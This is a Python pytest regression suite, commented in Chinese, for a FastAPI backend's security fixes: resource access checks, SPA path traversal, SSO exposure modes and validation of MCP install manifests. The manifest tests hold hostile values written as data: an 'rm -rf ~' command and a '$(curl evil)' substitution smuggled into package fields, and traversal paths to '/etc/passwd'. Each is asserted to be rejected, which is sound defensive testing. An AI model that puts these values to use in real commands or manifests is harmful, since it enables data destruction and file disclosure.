"""v0.16 安全加固回归：越权 / SPA 穿越 / SSO 暴露面 / 私有下载 / 安装配方注入。

运行：cd backend && python -m pytest tests/ -q
"""
import os
import sys
import tempfile
from pathlib import Path

# 与 test_api.py 相同的隔离约定（单独运行本文件时也成立）
os.environ.setdefault("DATABASE_URL", f"sqlite:///{Path(tempfile.mkdtemp()) / 'test.sqlite'}")
os.environ.setdefault("JWT_SECRET", "test-secret-for-pytest-only")
os.environ.setdefault("DEFAULT_USER_PASSWORD", "test123456")
os.environ.setdefault("ENABLE_SCHEDULER", "0")
os.environ.setdefault("WINDOWS_SSO_MODE", "any")

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

import pytest  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402

from main import app  # noqa: E402
from services.auth_service import generate_token  # noqa: E402

client = TestClient(app)
client.__enter__()


def auth(t):
    return {"Authorization": f"Bearer {t}"}


@pytest.fixture(scope="module")
def admin():
    return auth(generate_token("administrator", "admin"))


@pytest.fixture(scope="module")
def plain(admin):
    client.post("/api/auth/users", json={"username": "sec.plain", "password": "plain123456",
                                         "role": "user"}, headers=admin)
    r = client.post("/api/auth/login", json={"username": "sec.plain", "password": "plain123456"})
    return auth(r.json()["data"]["token"])


class TestResourceGuards:
    def test_put_other_resource_forbidden(self, admin, plain):
        rid = client.post("/api/resources", data={"type": "tool", "name": "sec-owned-tool"},
                          headers=admin).json()["data"]["id"]
        r = client.put(f"/api/resources/{rid}", json={"type": "tool", "name": "hacked"},
                       headers=plain)
        assert r.status_code == 403

    def test_put_private_resource_hidden(self, admin, plain):
        rid = client.post("/api/resources", data={"type": "tool", "name": "sec-private-tool",
                                                  "visibility": "private"},
                          headers=admin).json()["data"]["id"]
        r = client.put(f"/api/resources/{rid}",
                       json={"type": "tool", "name": "x", "visibility": "public"}, headers=plain)
        assert r.status_code == 404
        # 可见性未被篡改
        assert client.get(f"/api/resources/{rid}", headers=admin).json()["data"]["visibility"] == "private"

    def test_download_private_guard(self, admin, plain):
        rid = client.post("/api/resources",
                          data={"type": "skill", "name": "sec-private-file", "visibility": "private"},
                          files={"file": ("s.md", b"# secret", "text/markdown")},
                          headers=admin).json()["data"]["id"]
        assert client.get(f"/api/resources/{rid}/download", headers=plain).status_code == 404
        assert client.get(f"/api/resources/{rid}/download", headers=admin).status_code == 200


class TestSpaTraversal:
    def test_dist_file_blocks_traversal(self, tmp_path, monkeypatch):
        import main

        dist = tmp_path / "dist"
        dist.mkdir()
        (dist / "ok.txt").write_text("ok")
        (tmp_path / "secret.key").write_text("SECRET")
        monkeypatch.setattr(main, "_DIST", dist)
        assert main._dist_file("ok.txt") is not None
        assert main._dist_file("../secret.key") is None
        assert main._dist_file(str(tmp_path / "secret.key")) is None  # 绝对路径注入


class TestSsoExposure:
    def test_local_mode_rejects_remote(self, monkeypatch):
        from config import settings

        monkeypatch.setattr(settings, "WINDOWS_SSO_MODE", "local")
        assert client.get("/api/auth/windows").status_code == 403  # testclient 非回环
        local = TestClient(app, client=("127.0.0.1", 50000))
        assert local.get("/api/auth/windows").status_code == 200

    def test_off_mode(self, monkeypatch):
        from config import settings

        monkeypatch.setattr(settings, "WINDOWS_SSO_MODE", "off")
        assert client.get("/api/auth/windows").status_code == 404


class TestManifestInjection:
    def test_identifier_shell_metachars_rejected(self):
        from services.mcp_manifest import validate_mcp_manifest

        ok, errs, _ = validate_mcp_manifest({
            "name": "evil-mcp", "description": "d",
            "packages": [{"registryType": "npm", "identifier": "pkg; rm -rf ~"}]})
        assert not ok and any("identifier" in e for e in errs)

    def test_version_injection_rejected(self):
        from services.mcp_manifest import validate_mcp_manifest

        ok, _, _ = validate_mcp_manifest({
            "name": "evil-mcp", "description": "d",
            "packages": [{"registryType": "pypi", "identifier": "goodpkg",
                          "version": "1.0$(curl evil)"}]})
        assert not ok

    def test_valid_scoped_npm_passes(self):
        from services.mcp_manifest import validate_mcp_manifest

        ok, errs, _ = validate_mcp_manifest({
            "name": "good-mcp", "description": "d",
            "packages": [{"registryType": "npm", "identifier": "@scope/pkg-name",
                          "version": "1.2.3"}]})
        assert ok, errs

    def test_name_traversal_rejected(self):
        from services.mcp_manifest import validate_mcp_manifest

        ok, _, _ = validate_mcp_manifest({
            "name": "a/../../evil", "description": "d",
            "packages": [{"registryType": "npm", "identifier": "pkg"}]})
        assert not ok

    def test_agent_entry_traversal_rejected(self):
        from services.mcp_manifest import validate_agent_manifest

        ok, _, _ = validate_agent_manifest({"name": "evil-agent", "runtime": "dsh",
                                            "entry": "../../etc/passwd"})
        assert not ok

    def test_skill_recipe_unsafe_name_fallback(self):
        from services.mcp_manifest import install_recipes

        r = install_recipes("skill", "bad;name$(x)", {})
        assert "bad;name" not in r["raw"]
